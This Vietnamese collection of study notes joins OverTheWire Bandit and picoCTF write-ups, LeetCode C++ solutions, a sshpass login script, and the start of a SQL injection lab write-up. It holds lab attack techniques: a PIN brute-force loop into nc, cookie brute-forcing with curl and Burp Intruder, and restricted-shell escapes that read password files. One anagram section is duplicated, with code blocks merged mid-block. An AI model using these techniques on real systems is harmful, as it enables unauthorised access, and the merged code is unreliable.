cd repo30 && cat README.md   # "just an epmty file... muahaha" — trêu đùa, không có gì
```

`git log --all`, `git fsck --unreachable`, `git notes list` đều không ra gì. Thử
liệt kê **toàn bộ ref** (không chỉ branch/tag thông thường):

```bash
git show-ref
```
```
bfc06d1... refs/heads/master
bfc06d1... refs/remotes/origin/HEAD
bfc06d1... refs/remotes/origin/master
6a76bc8... refs/tags/secret          ← tag ẩn, không hiện qua `git tag -l`
```

```bash
git show refs/tags/secret
```
→ in ra mật khẩu trực tiếp.

**Bài học:** `git tag -l` có thể không liệt kê hết mọi ref; `git show-ref`
(không tham số) in ra tất cả, kể cả ref bất thường.

---

## 3. Bandit 31 → 32 — Push file theo yêu cầu server

```bash
git clone ssh://bandit31-git@bandit.labs.overthewire.org:2220/home/bandit31-git/repo repo31
cd repo31 && cat README.md
```
```
Details:
    File name: key.txt
    Content: 'May I come in?'
    Branch: master
```

```bash
echo 'May I come in?' > key.txt
git add -f key.txt        # -f cần thiết vì .gitignore có thể đang chặn key.txt
git commit -m "add key.txt"
git push origin master
```

Server validate nội dung file ngay trong quá trình nhận push, in mật khẩu ra
`remote:` log trước khi cố tình từ chối (`pre-receive hook declined`) —
`[remote rejected]` là hành vi dự kiến của level, không phải lỗi.

---

## 4. LeetCode 1 — Two Sum

**Đề bài:** Tìm chỉ số hai phần tử trong mảng có tổng bằng `target`, chỉ có
đúng một đáp án, không dùng lại cùng một phần tử.

**Sai lầm ban đầu:** áp nhầm pattern sliding window (chỉ xét cặp liền kề) —
không đúng vì hai số cần tìm có thể nằm ở bất kỳ vị trí nào trong mảng, không
nhất thiết liên tiếp.

**Lời giải đúng — hash map, O(n):**
```cpp
vector<int> twoSum(vector<int>& nums, int target) {
    unordered_map<int, int> seen; // value -> index
    for (int i = 0; i < nums.size(); i++) {
        int need = target - nums[i];
        if (seen.count(need)) return {seen[need], i};
        seen[nums[i]] = i;
    }
    return {};
}
```

**Cơ chế:**
- `need = target - nums[i]`: số còn thiếu để đủ tổng.
- `seen.count(need)`: tra cứu O(1) xem `need` đã gặp trước đó chưa (thay vì
  dò lại cả mảng — đây là lý do đạt O(n) thay vì O(n²)).
- `seen[nums[i]] = i`: lưu lại **sau** khi kiểm tra, tránh phần tử tự ghép với
  chính nó.
- `map[key]` dùng ngoặc **vuông** để đọc/ghi value; `map.count(key)` dùng
  ngoặc **tròn** vì là gọi hàm kiểm tra tồn tại key — không nhầm hai cú pháp.

**Độ phức tạp:** O(n) thời gian, O(n) bộ nhớ (cho hash map).
# Write-up: Bandit 32 → 33 — Thoát khỏi Uppershell

**Đề bài:** Shell của bandit33 là một chương trình đặc biệt, không phải
`/bin/bash`. Tìm cách thoát ra.

**Phân tích:**
```bash
$ ls -la
-rwsr-x--- 1 bandit33 bandit32 15136 Sep 26 21:53 uppershell
```
File `uppershell` có cờ **setuid** (`s` trong quyền chủ sở hữu) — chạy với
quyền của bandit33. Khi SSH vào, màn hình hiện:
```
WELCOME TO THE UPPERCASE SHELL
>>
```
Mọi lệnh gõ vào đều bị **chuyển thành chữ IN HOA** trước khi thực thi (ví dụ
`ls` → `LS`), nên mọi lệnh thường đều báo "command not found" vì Linux phân
biệt hoa-thường và không có lệnh nào tên `LS`.

**Khai thác:**
```bash
>> $0
$
```
`$0` là biến chứa **đường dẫn tới shell hiện tại** — giá trị này vốn đã lưu
sẵn dạng chữ thường trong bộ nhớ (không phải ký tự người dùng gõ ra nên không
bị chuyển hoa). Gõ `$0` khiến chương trình thực thi lại chính shell đó, mở ra
một **bash thật**, thoát khỏi giới hạn chữ hoa.

Sau đó tìm mật khẩu như bình thường:
```bash
$ cat /etc/bandit_pass/bandit33
```

**Bài học:** Khi một "bộ lọc" chặn các ký tự/lệnh người dùng gõ vào, các biến
**có sẵn giá trị trong môi trường** (`$0`, `$SHELL`, biến môi trường khác)
thường không đi qua bộ lọc đó — vì bộ lọc xử lý *input thô*, còn biến được
*shell tự thay thế (expand)* bằng giá trị đã lưu sẵn trước khi bị chuyển đổi.

---

Hoàn thành toàn bộ chuỗi Bandit (Level 0 → 33). Level 34 chưa tồn tại tại thời
điểm làm bài.
# Write-up tổng kết: OverTheWire Bandit (Level 0 → 33)

Hoàn thành toàn bộ chuỗi Bandit hiện có. Level 34 chưa tồn tại tại thời điểm
làm bài.

## Nhóm kỹ năng đã rèn luyện

### Level 0–23: Nền tảng Linux & thao tác file
Làm quen với `ssh`, điều hướng thư mục, quyền file (`chmod`, SUID/SGID), nén
và giải nén (`tar`, `gzip`, `bzip2`), mã hóa cơ bản (base64, ROT13, hex, xxd),
tìm kiếm file (`find`), xử lý văn bản (`grep`, `sort`, `cut`, `awk`), socket
và mạng cơ bản (`nc`, SSL/`openssl`), cron job, và các binary SUID khai thác
qua biến môi trường hoặc `PATH`.

### Level 24 → 25: Brute-force qua socket
Daemon lắng nghe ở một cổng cố định, yêu cầu gửi mật khẩu + pin 4 chữ số qua
**một kết nối duy nhất**. Dùng `for`/`seq`/`printf` sinh 10000 dòng thử, pipe
thẳng vào `nc`:
```bash
(for i in $(seq 0 9999); do printf "%s %04d\n" "<password>" "$i"; done) | nc localhost 30002
```
**Điểm mấu chốt:** `%04d` làm tròn đủ 4 chữ số, `\n` tách từng lượt thử, toàn
bộ output của vòng lặp được pipe qua một kết nối `nc` duy nhất thay vì mở lại
kết nối cho mỗi lần thử.

### Level 25 → 26: Thoát khỏi restricted shell qua `more`
Shell của user là script chỉ chạy `more ~/text.txt` rồi thoát. Nếu nội dung
dài hơn màn hình, `more` dừng ở `--More--`, tại đó phím `v` mở `vi`, và từ
`vi` dùng `:set shell=/bin/bash` + `:shell` để lấy shell thật. Trick: **thu
nhỏ cửa sổ terminal** trước khi SSH để buộc nội dung tràn quá một trang.
Đăng nhập bằng **SSH private key** (không phải mật khẩu), đúng cổng `2220`
(không phải `localhost` cổng 22 mặc định), và thêm cờ
`-o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa` cho key
RSA cũ.

### Level 26 → 27: SUID binary chạy lệnh thay vì đọc file
Binary setuid nhận tham số như một **lệnh để thực thi**, không phải đường dẫn
file để đọc:
```bash
./bandit27-do cat /etc/bandit_pass/bandit27
```

### Level 27 → 31: Git — đọc và ghi lịch sử
Chuỗi 4 level xoay quanh git, mỗi level thêm một lớp khó:
- **27→28:** mật khẩu nằm ngay trong `README.md` sau khi `git clone`.
- **28→29:** mật khẩu bị xóa ở commit mới nhất ("fix info leak"); tìm lại ở
  commit trước đó bằng `git show <hash>:README.md`.
- **29→30:** mật khẩu bị thay bằng placeholder trên `master`; dữ liệu thật
  nằm ở một **branch khác** (`origin/dev`), tìm qua `git log --all --oneline`.
- **30→31:** không có gì trong commit, branch, hay dangling object
  (`git fsck --unreachable` rỗng); mật khẩu nằm ở một **tag ẩn**, chỉ thấy
  qua `git show-ref` (không dùng `--all`, flag này không tồn tại cho lệnh
  này) thay vì `git tag -l`.

**Lưu ý chung cho URL SSH git:** luôn chỉ rõ cổng bằng `:2220` ngay sau
hostname (`ssh://user@host:2220/path`), nếu không sẽ mặc định nối cổng 22 và
bị từ chối.

### Level 31 → 32: Push file theo yêu cầu server
Server validate nội dung file trong lúc nhận push, trả mật khẩu qua log
`remote:` trước khi cố tình từ chối push (`pre-receive hook declined`):
```bash
echo 'May I come in?' > key.txt
git add -f key.txt   # -f vì .gitignore có thể đang chặn file
git commit -m "add key.txt"
git push origin master
```

### Level 32 → 33: Thoát khỏi "uppershell"
Mọi lệnh gõ vào bị tự động chuyển thành chữ HOA trước khi chạy, khiến lệnh
thường luôn báo "not found". Biến `$0` (đường dẫn shell hiện tại) đã có sẵn
giá trị chữ thường trong bộ nhớ, không bị bộ lọc input chạm tới:
```bash
>> $0
$
```
Mở ra bash thật, đọc mật khẩu bình thường.

## Bài học xuyên suốt

1. **Luôn đọc kỹ file cấu hình và script** (`/etc/passwd`, nội dung shell)
   trước khi đoán cách khai thác — đáp án thường nằm ngay trước mắt.
2. **Lỗi SSH `Permission denied` thường do 4 nguyên nhân:** sai phương thức
   xác thực (key vs password), sai cổng, thuật toán mã hóa bị chặn, hoặc
   quyền file key quá rộng — kiểm tra lần lượt từng nguyên nhân.
3. **Git lưu trữ nhiều hơn những gì `git log` mặc định hiển thị:** branch
   khác, tag ẩn, commit cũ bị "xóa" trên HEAD — luôn kiểm tra `--all`,
   `show-ref`, `fsck --unreachable` khi nghi ngờ dữ liệu bị giấu.
4. **Bộ lọc input (restricted shell, uppercase shell...) thường chỉ chặn
   những gì người dùng gõ trực tiếp**, không chặn được giá trị đã có sẵn
   trong biến môi trường (`$0`, `$SHELL`) hay cơ chế shell tự mở rộng
   (`more` → `vi` → `:shell`).
# [DevSecOps Automation] Xây dựng công cụ CLI tự động hóa kết nối SSH 

**Date:** 16/10/2026
**Topics:** Bash Scripting, Automation, SSH Protocol, Defensive Programming.

---

## 1. Đặt vấn đề (The Problem)
Trong quá trình giải quyết các thử thách của hệ thống OverTheWire (Bandit Wargame), tôi nhận thấy một thao tác lặp đi lặp lại rất tốn thời gian: Cứ qua mỗi level, tôi lại phải gõ thủ công một chuỗi lệnh SSH dài dòng để đăng nhập (`ssh banditX@bandit.labs.overthewire.org -p 2220`), sau đó chờ hệ thống hỏi mật khẩu rồi mới copy/paste mật khẩu vào. 

Với tư duy của một kỹ sư DevSecOps, **bất cứ thứ gì phải làm thủ công từ 3 lần trở lên đều nên được tự động hóa**. Tuy nhiên, lệnh `ssh` mặc định được thiết kế để chặn việc truyền mật khẩu trực tiếp qua dòng lệnh (nhằm bảo mật). Do đó, tôi đã xây dựng một công cụ Bash Script nhỏ gọn kết hợp với `sshpass` để giải quyết triệt để rào cản này.

## 2. Mã nguồn công cụ (The Script: `bandit.sh`)

Công cụ này cho phép tôi đăng nhập vào bất kỳ level nào chỉ với một cú pháp duy nhất: 
`./bandit.sh <level> "<password>"`

```bash
#!/bin/bash

# Khối lập trình phòng thủ: Kiểm tra số lượng tham số đầu vào
if [ "$#" -ne 2 ]; then
    echo "Loi: Thieu hoac sai tham so!"
    echo "Cach dung: ./bandit.sh <level> <password>"
    echo "Vi du: ./bandit.sh 27 \"STJLJBRRph...\""
    exit 1
fi

LEVEL=$1
PASSWORD=$2

echo "Dang tu dong ket noi toi Bandit Level $LEVEL..."

# Thực thi SSH tự động bỏ qua cảnh báo Host Key và tự động điền mật khẩu
sshpass -p "$PASSWORD" ssh -o StrictHostKeyChecking=no bandit$LEVEL@bandit.labs.overthewire.org -p 2220
# Write-up: LeetCode 242 - Valid Anagram

* **Độ khó:** Easy
* **Dạng bài (Pattern):** Hash Table / Frequency Counting / Array
* **Đường dẫn:** [242. Valid Anagram](https://leetcode.com/problems/valid-anagram/)

---

## 1. Tóm tắt đề bài
Cho hai chuỗi $s$ và $t$. Kiểm tra xem $t$ có phải là **từ đảo chữ** (anagram) của $s$ hay không. 

> **Anagram là gì?** Hai chuỗi là anagram của nhau nếu chúng được tạo thành từ cùng một tập hợp các ký tự với số lần xuất hiện của mỗi ký tự hoàn toàn giống nhau, chỉ khác biệt ở thứ tự sắp xếp.

---

## 2. Tư duy giải thuật (Intuition)

### Cách 1: Bảng đếm tần suất / Cân bằng số đếm (Khuyên dùng - Optimal)
Thay vì tạo 2 Bảng băm (Hash Map) để đếm số lượng ký tự của từng chuỗi rồi so sánh, ta áp dụng nguyên lý **"Cán cân thanh toán"**:
1. **Kiểm tra độ dài:** Nếu $s.length() \neq t.length()$, hai chuỗi không thể là anagram $\rightarrow$ Trả về `false` ngay lập tức (Early Exit).
2. **Cập nhật tần suất:** Duyệt qua từng vị trí $i$ của cả hai chuỗi đồng thời:
   * Ký tự $s[i]$ xuất hiện bên $s$: **Cộng 1** vào bảng đếm.
   * Ký tự $t[i]$ xuất hiện bên $t$: **Trừ 1** khỏi bảng đếm.
3. **Kiểm tra số dư:** Sau khi duyệt xong, nếu $s$ và $t$ chứa tập hợp ký tự hoàn toàn giống nhau, tất cả các vị trí đếm phải triệt tiêu về $0$. Nếu tồn tại bất kỳ ký tự nào có số dư khác $0$, trả về `false`.

---

## 3. Cài đặt thuật toán (C++)

### Phương án A: Tối ưu bộ nhớ với Mảng cố định (Dành cho chữ cái $a \rightarrow z$)
Vì điều kiện mặc định của đề bài chỉ gồm các chữ cái tiếng Anh in thường, ta dùng mảng `int count[26]` thay cho Hash Map để đạt hiệu năng tối đa.

```cpp
#include <string>
#include <vector>

using namespace std;

class Solution {
public:
    bool isAnagram(string s, string t) {
        if (s.length() != t.length()) return false;

        int count[26] = {0};

        for (int i = 0; i < s.length(); i++) {
            count[s[i] - 'a']++;
            count[t[i] - 'a']--;
        }

        for (int i = 0; i < 26; i++) {
            if (count[i] != 0) {
                return false;
            }
        }

        return true;
    }
};# Write-up: LeetCode 242 - Valid Anagram

* **Độ khó:** Easy
* **Dạng bài (Pattern):** Hash Table / Frequency Counting / Array
* **Đường dẫn:** [242. Valid Anagram](https://leetcode.com/problems/valid-anagram/)

---

## 1. Tóm tắt đề bài
Cho hai chuỗi $s$ và $t$. Kiểm tra xem $t$ có phải là **từ đảo chữ** (anagram) của $s$ hay không. 

> **Anagram là gì?** Hai chuỗi là anagram của nhau nếu chúng được tạo thành từ cùng một tập hợp các ký tự với số lần xuất hiện của mỗi ký tự hoàn toàn giống nhau, chỉ khác biệt ở thứ tự sắp xếp.

---

## 2. Tư duy giải thuật (Intuition)

### Cách 1: Bảng đếm tần suất / Cân bằng số đếm (Khuyên dùng - Optimal)
Thay vì tạo 2 Bảng băm (Hash Map) để đếm số lượng ký tự của từng chuỗi rồi so sánh, ta áp dụng nguyên lý **"Cán cân thanh toán"**:
1. **Kiểm tra độ dài:** Nếu $s.length() \neq t.length()$, hai chuỗi không thể là anagram $\rightarrow$ Trả về `false` ngay lập tức (Early Exit).
2. **Cập nhật tần suất:** Duyệt qua từng vị trí $i$ của cả hai chuỗi đồng thời:
   * Ký tự $s[i]$ xuất hiện bên $s$: **Cộng 1** vào bảng đếm.
   * Ký tự $t[i]$ xuất hiện bên $t$: **Trừ 1** khỏi bảng đếm.
3. **Kiểm tra số dư:** Sau khi duyệt xong, nếu $s$ và $t$ chứa tập hợp ký tự hoàn toàn giống nhau, tất cả các vị trí đếm phải triệt tiêu về $0$. Nếu tồn tại bất kỳ ký tự nào có số dư khác $0$, trả về `false`.

---

## 3. Cài đặt thuật toán (C++)

### Phương án A: Tối ưu bộ nhớ với Mảng cố định (Dành cho chữ cái $a \rightarrow z$)
Vì điều kiện mặc định của đề bài chỉ gồm các chữ cái tiếng Anh in thường, ta dùng mảng `int count[26]` thay cho Hash Map để đạt hiệu năng tối đa.

```cpp
#include <string>
#include <vector>

#include <string>
#include <unordered_map>

using namespace std;

class Solution {
public:
    bool isAnagram(string s, string t) {
        if (s.length() != t.length()) return false;

        unordered_map<char, int> charCount;

        // Đếm tần suất xuất hiện
        for (int i = 0; i < s.length(); i++) {
            charCount[s[i]]++;
            charCount[t[i]]--;
        }

        // C++17 Structured Binding: Tách trực tiếp [key, value]
        for (auto const& [key, value] : charCount) {
            if (value != 0) {
                return false;
            }
        }

        return true;
    }
};

        
# [Write-up] picoCTF: Web Exploitation Fundamentals & Automation

**Author:** [Tên của bạn]
**Date:** 18/10/2026
**Tags:** `Web Exploitation`, `DevSecOps`, `Bash Scripting`, `HTTP Protocol`, `Information Disclosure`

---

## Lời nói đầu (Introduction)
Bộ tài liệu này ghi chép lại quá trình phân tích và khai thác 4 thử thách cơ bản trong mảng Web Exploitation của hệ thống picoCTF (phiên bản triển khai trên CyLab Academy). Các kỹ thuật được sử dụng bao trùm từ việc rà soát mã nguồn tĩnh (Static Analysis), thao túng giao thức HTTP, cho đến việc tự động hóa tấn công Brute-force bằng Bash Script - mang đậm tư duy của một kỹ sư DevSecOps.

---

## 1. Challenge: Insp3ct0r (Easy)

### Đặt vấn đề
Bài toán yêu cầu tìm kiếm lá cờ bị chia nhỏ và cất giấu bên trong các thành phần cấu tạo nên trang web (Frontend).

### Phân tích và Khai thác (The Exploit)
Một trang web cơ bản được xây dựng từ 3 thành phần chính: HTML (khung xương), CSS (giao diện) và JavaScript (tương tác). Bằng cách sử dụng công cụ Developer Tools (F12) trên trình duyệt, ta có thể dễ dàng kiểm tra mã nguồn (Inspect) của cả 3 thành phần này:

1.  **Phần 1/3 (HTML):** Xem mã nguồn trang (Ctrl + U). Kéo xuống cuối file `index.html`, ta tìm thấy một đoạn comment chứa phần đầu của cờ:
    `<!-- Html is neat. Anyways have 1/3 of the flag: academy{tru3_d3 -->`
2.  **Phần 2/3 (CSS):** Truy cập vào đường link chứa file `mycss.css`. Ở dòng cuối cùng, phần thứ hai được giấu trong comment của CSS:
    `/* You need CSS to make pretty pages. Here's part 2/3 of the flag: t3ct1ve_0r_ju5t */`
3.  **Phần 3/3 (JavaScript):** Truy cập vào file `myjs.js`. Tương tự, phần cuối của cờ nằm ở dòng cuối:
    `/* Javascript sure is neat. Anyways part 3/3 of the flag: _lucky?6679a3ba} */`

**Flag:** `academy{tru3_d3t3ct1ve_0r_ju5t_lucky?6679a3ba}`

---

## 2. Challenge: GET aHEAD (Easy)

### Đặt vấn đề
Giao diện trang web có hai nút bấm để thay đổi màu nền (đỏ và xanh). Gợi ý yêu cầu ta hãy "đi trước một bước" (GET aHEAD) và nhắc nhở rằng chúng ta có nhiều hơn 2 sự lựa chọn.

### Phân tích và Khai thác (The Exploit)
Trong giao thức mạng HTTP, `GET` và `POST` là hai phương thức (Method) phổ biến nhất (tương ứng với 2 nút bấm trên trang). Tuy nhiên, tên bài toán đã cố tình viết hoa chữ **HEAD**. 

Phương thức `HEAD` hoạt động hệt như `GET`, nhưng nó yêu cầu máy chủ chỉ trả về phần Header (thông tin cấu hình) chứ không tải về phần Body (giao diện trang web). Người ra đề đã lén nhúng lá cờ vào phần Header này.

Thay vì dùng phần mềm trung gian như Burp Suite để can thiệp gói tin mất thời gian, ta sử dụng công cụ CLI `curl` mạnh mẽ trên Linux để truy vấn trực tiếp:

```bash
# Tham số -I ép curl gửi đi một yêu cầu HTTP dạng HEAD thay vì GET mặc định
curl -I http://mercury.picoctf.net:xxxx/
```
*Kết quả trả về trên Terminal sẽ xuất hiện một dòng Header chứa lá cờ cần tìm.*

---

## 3. Challenge: Cookies (Easy - Medium)

### Đặt vấn đề
Trang web có một ô tìm kiếm tên các loại bánh quy. Khi nhập đúng định dạng, hệ thống cấp cho người dùng một thẻ Cookie có tên biến là `name` và mang giá trị bằng số nguyên (ví dụ: `name=0`). Cờ được giấu dưới một con số bí mật.

### Phân tích và Khai thác (The Exploit)
Đây là một lỗ hổng **Cookie Manipulation** (Thao túng bộ nhớ tạm) rất điển hình. Khi thay đổi giá trị của Cookie `name` thành 1, 2, 3... thông qua tab Application trong Developer Tools (F12) và tải lại trang, giao diện web sẽ thay đổi tương ứng.

**Tự động hóa với DevSecOps Mindset:**
Việc dò số thủ công (Brute-force) bằng tay trên trình duyệt là phi thực tế nếu con số mục tiêu lớn. Để tối ưu hóa, tôi đã xây dựng một vòng lặp Bash Script ép máy tính gửi tự động hàng loạt gói tin truy vấn kèm Cookie giả mạo bằng công cụ `curl`:

```bash
for i in $(seq 1 30); do 
    echo "Dang thu Cookie name=$i..."
    # -s: chạy ngầm; -L: bám theo các lệnh chuyển hướng (redirect) của máy chủ
    curl -s -L --cookie "name=$i" http://chatelaine.cylabacademy.net:26865/check | grep -o "academy{.*}"
done
```
**Cơ chế hoạt động:** Vòng lặp bắn 30 phát đạn mang theo cookie từ 1 đến 30 vào endpoint `/check`. Lệnh `grep` đóng vai trò như một chiếc màng lọc, tự động gạt bỏ mọi rác HTML và chỉ in ra màn hình chuỗi ký tự nào có định dạng của lá cờ.

**Flag:** `academy{3v3ry1_l0v3s_c00k135_90a3a7cb}`

---

## 4. Challenge: Scavenger Hunt (Easy)

### Đặt vấn đề
Bài tập yêu cầu tìm 5 mảnh ghép của lá cờ bị giấu ở các "điểm mù" khác nhau trên máy chủ. Mỗi khi tìm thấy một mảnh, hệ thống sẽ để lại câu đố (manh mối) chỉ đường đến mảnh tiếp theo.

### Phân tích và Khai thác (The Exploit)
Bài toán này khai thác lỗ hổng **Information Disclosure** (Rò rỉ thông tin nhạy cảm), phơi bày các tệp tin hệ thống do sự bất cẩn của quản trị viên (SysAdmin).

*   **Mảnh 1:** Xem Source Code HTML (`index.html`) $\rightarrow$ Thu được mảnh 1: `academy{t`
*   **Mảnh 2:** Truy cập file CSS (`mycss.css`) $\rightarrow$ Thu được mảnh 2: `h4ts_4_l0` và câu đố về Google Indexing.
*   **Mảnh 3 (Googlebot):** Bất kỳ website nào cũng dùng tệp `robots.txt` để giao tiếp với các con bọ tìm kiếm (crawler). Truy cập `http://.../robots.txt` $\rightarrow$ Thu được mảnh 3: `t_0f_pl4c` và câu đố về máy chủ Apache.
*   **Mảnh 4 (Apache Server):** Máy chủ Apache mặc định dùng tệp tin ẩn `.htaccess` để cấu hình quyền truy cập. Truy cập `http://.../.htaccess` $\rightarrow$ Thu được mảnh 4: `3s_2_l00k` và câu đố về máy tính Mac.
*   **Mảnh 5 (macOS Artifacts):** Hệ điều hành máy Mac luôn tự động sinh ra tệp ẩn `.DS_Store` để lưu thuộc tính thư mục. Quản trị viên đã vô tình đẩy cả file này lên máy chủ Public. Truy cập `http://.../.DS_Store` $\rightarrow$ Thu được phần cuối cùng của lá cờ.

Ghép 5 mảnh lại theo đúng thứ tự, ta hoàn thành cuộc đi săn.

---
*Documented by [HoangLongUIT] - Hành trình chinh phục Cyber Security & DevSecOps.*
# [Write-up] picoCTF: Cookies (Web Exploitation)

**Công cụ sử dụng:** Burp Suite (Tính năng Intruder)
**Kỹ thuật:** Cookie Manipulation, Automated Brute-force

## 1. Đặt vấn đề
Thử thách cung cấp một trang web có ô tìm kiếm tên các loại bánh quy (cookies). Nếu nhập đúng loại bánh (ví dụ: `snickerdoodle`), trang web báo thành công nhưng không hiển thị cờ. Gợi ý của bài toán nằm ở chính tên của nó: "Cookies" - một thẻ lưu trữ dữ liệu của trình duyệt.

## 2. Phân tích lỗ hổng (Vulnerability Analysis)
Khi ta tìm kiếm một loại bánh quy hợp lệ, máy chủ trả về một HTTP Response có chứa lệnh cài đặt cookie: `name=0` (hoặc 1, 2, 3...). 
Điều này chứng tỏ ứng dụng web đang quyết định nội dung hiển thị dựa trên giá trị của cookie `name`. Lỗ hổng ở đây là người dùng hoàn toàn có thể **tự ý sửa đổi giá trị cookie** này để ép máy chủ trả về các trang web ẩn, và một trong số đó đang giấu lá cờ (flag).

## 3. Quá trình khai thác (Exploitation Steps)
Thay vì đổi số thủ công trên trình duyệt hàng chục lần rất mất thời gian, chúng ta sẽ sử dụng công cụ **Burp Suite Intruder** để tự động hóa quá trình dò tìm (Brute-force).

### Bước 1: Bắt gói tin (Capture Request)
1. Mở trình duyệt tích hợp của Burp Suite (đảm bảo tính năng *Intercept is ON*).
2. Truy cập trang web và nhập chữ `snickerdoodle` vào ô tìm kiếm.
3. Burp Suite sẽ tóm được gói tin HTTP Request có chứa đoạn: `Cookie: name=0`.

### Bước 2: Khóa mục tiêu (Set Payload Position)
1. Nhấn `Ctrl + I` (hoặc chuột phải chọn *Send to Intruder*) để đẩy gói tin sang trạm tấn công tự động.
2. Chuyển sang tab **Intruder > Positions**.
3. Nhấn nút **Clear §** để xóa toàn bộ các đánh dấu mặc định của phần mềm.
4. Bôi đen duy nhất con số `0` ở dòng `Cookie: name=0` và nhấn **Add §**. 
5. Kết quả gói tin được đánh dấu chuẩn xác: `Cookie: name=§0§`.
*(Hành động này ra lệnh cho Burp Suite: Chỉ thay đổi dữ liệu vào đúng vị trí của con số 0).*

### Bước 3: Nạp đạn (Configure Payloads)
1. Chuyển sang tab **Intruder > Payloads**.
2. Đổi ô *Payload type* thành **Numbers** (Dải số).
3. Thiết lập thông số vòng lặp:
   - **From:** `1`
   - **To:** `30` (Dò trong khoảng 30 giá trị đầu tiên là đủ)
   - **Step:** `1`

### Bước 4: Khai hỏa và Tìm cờ (Attack & Analyze)
1. Nhấn nút **Start attack**. Burp Suite sẽ tự động gửi 30 gói tin với cookie thay đổi liên tục từ 1 đến 30.
2. **Tuyệt chiêu lọc kết quả:** Thay vì click đọc từng gói tin, ta chỉ cần quan sát cột **Length** (Độ dài mã nguồn trả về). 
3. Hầu hết các phản hồi trả về giao diện bánh quy bình thường nên có thông số Length giống hệt nhau. Tuy nhiên, tại gói tin **số 18** (Payload = 18), cột Length hiển thị một con số **khác biệt hoàn toàn**.
4. Click vào gói tin số 18, kiểm tra phần **Response > Raw**, cuộn xuống dưới cùng và lá cờ đã hiện ra rành rành trong mã nguồn HTML.

## 4. Kết quả (Flag)
Lá cờ thu được từ gói tin có cookie số 18 là:
**`academy{3v3ry1_l0v3s_c00k135_90a3a7cb}`**

---
*Tài liệu được ghi chép để theo dõi tiến trình học tập bảo mật web và DevSecOps.*
# \[Write-up\] LeetCode 128: Longest Consecutive Sequence

**Độ khó:** Medium
**Chủ đề:** Array, Hash Table
**Ràng buộc cốt lõi:** Thuật toán phải chạy trong thời gian $\mathcal{O}(n)$.

## 1. Phân tích bài toán
Đề bài yêu cầu tìm chiều dài của chuỗi các số nguyên liên tiếp dài nhất trong một mảng chưa sắp xếp. 

**Cách tiếp cận ngây thơ (Brute Force / Sorting):**
Cách dễ nghĩ nhất là sắp xếp lại mảng (ví dụ: `[100, 4, 200, 1, 3, 2]` thành `[1, 2, 3, 4, 100, 200]`), sau đó duyệt qua một lượt để đếm. Tuy nhiên, các thuật toán sắp xếp tốt nhất cũng tiêu tốn $\mathcal{O}(n \log n)$ thời gian. Điều này vi phạm nghiêm trọng yêu cầu $\mathcal{O}(n)$ của đề bài.

## 2. Lựa chọn Cấu trúc dữ liệu: Hash Set
Để đạt được $\mathcal{O}(n)$, ta cần một cấu trúc dữ liệu cho phép:
1.  Loại bỏ các phần tử trùng lặp (tránh làm việc thừa).
2.  Tra cứu sự tồn tại của một phần tử bất kỳ với thời gian $\mathcal{O}(1)$.
$\Rightarrow$ `std::unordered_set` (Hash Set) là mảnh ghép hoàn hảo.

## 3. Tư duy Thuật toán (The $O(n)$ Trick)
Điểm sáng tạo nhất của thuật toán này là **chỉ bắt đầu đếm tại con số nhỏ nhất của mỗi chuỗi**.

*   Làm sao để biết `num` là số nhỏ nhất của chuỗi? Ta chỉ cần kiểm tra xem `num - 1` có tồn tại trong Set hay không.
    *   Nếu có $\rightarrow$ `num` nằm giữa chuỗi, bỏ qua.
    *   Nếu KHÔNG $\rightarrow$ `num` chính là điểm khởi đầu. Kích hoạt vòng lặp `while` đếm tiến lên (`num + 1`, `num + 2`...) cho đến khi đứt đoạn.

## 4. Những cạm bẫy thực tế (Troubleshooting)

Trong quá trình triển khai, có 2 nguyên nhân cực kỳ phổ biến dẫn đến lỗi **Time Limit Exceeded (TLE)** đã được khắc phục:

1.  **Lỗi vòng lặp vô hạn (Infinite Loop):**
    Khi dùng vòng lặp `while` để đếm tiến lên, phải nhớ cộng dồn vào **biến đếm tạm thời** (ví dụ: `cnumber`), tuyệt đối không kiểm tra cứng một giá trị `nums[i] + 1` liên tục vì nó sẽ không bao giờ thay đổi, khiến vòng lặp kẹt mãi mãi.
2.  **Lặp qua mảng gốc chứa nhiều phần tử trùng lặp:**
    Nếu duyệt bằng vòng `for (int i = 0; i < nums.size(); i++)` qua mảng `nums` ban đầu, ta sẽ lãng phí thời gian tra cứu cho các số bị lặp lại hàng vạn lần. 
    $\Rightarrow$ **Giải pháp tối ưu:** Duyệt trực tiếp qua các phần tử của `unordered_set` (`for (int num : myset)`). Set đã tự động xóa hết bộ lặp, nên vòng `for` sẽ chạy với số vòng tối thiểu.

## 5. Mã nguồn C++ Hoàn chỉnh (Accepted)

```cpp
#include <vector>
#include <unordered_set>
#include <algorithm>

using namespace std;

class Solution {
public:
    int longestConsecutive(vector<int>& nums) {
        // 1. Nạp mảng vào Hash Set để lấy đặc quyền tra cứu O(1) và lọc trùng
        unordered_set<int> myset(nums.begin(), nums.end());
        int maxlen = 0;

        // 2. Chỉ duyệt qua các phần tử duy nhất ĐÃ NẰM TRONG SET
        for (int num : myset) {
            
            // 3. Khóa mục tiêu: Chỉ bắt đầu đếm nếu đây là số nhỏ nhất của chuỗi
            if (myset.find(num - 1) == myset.end()) {
                int cnumber = num;
                int clen = 1;

                // 4. Đếm tiến lên
                while (myset.find(cnumber + 1) != myset.end()) {
                    cnumber++;
                    clen++;
                }

                // 5. Cập nhật kỷ lục
                maxlen = max(maxlen, clen);
            }
        }

        return maxlen;
    }
};
```

## 6. Đánh giá độ phức tạp
*   **Thời gian (Time Complexity):** $\mathcal{O}(n)$. Mặc dù có vòng lặp `while` lồng trong vòng lặp `for`, nhưng lệnh trong `while` chỉ thực thi đối với những chuỗi hợp lệ. Tính tổng thể, mỗi con số trong mảng chỉ được truy cập tối đa 2 lần.
*   **Không gian (Space Complexity):** $\mathcal{O}(n)$. Hash Set cần cấp phát bộ nhớ để lưu trữ tối đa $n$ phần tử của mảng.
# 📝 WebSec Write-up: SQL Injection (PortSwigger)

**Author:** [Your Name]
**Date:** October 25, 2026
**Category:** SQL Injection (SQLi)

---

## Lab 1: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

*   **Mức độ:** Apprentice
*   **Mục tiêu:** Vượt qua bộ lọc `released = 1` để hiển thị các sản phẩm đang bị ẩn.
*   **Điểm yếu (Vulnerability):** Tham số `category` trên URL truyền trực tiếp dữ liệu vào truy vấn SQL mà không được sanitize (làm sạch).
*   **Truy vấn gốc mô phỏng:** 
    ```sql
    SELECT * FROM products WHERE category = '[Input]' AND released = 1
    ```
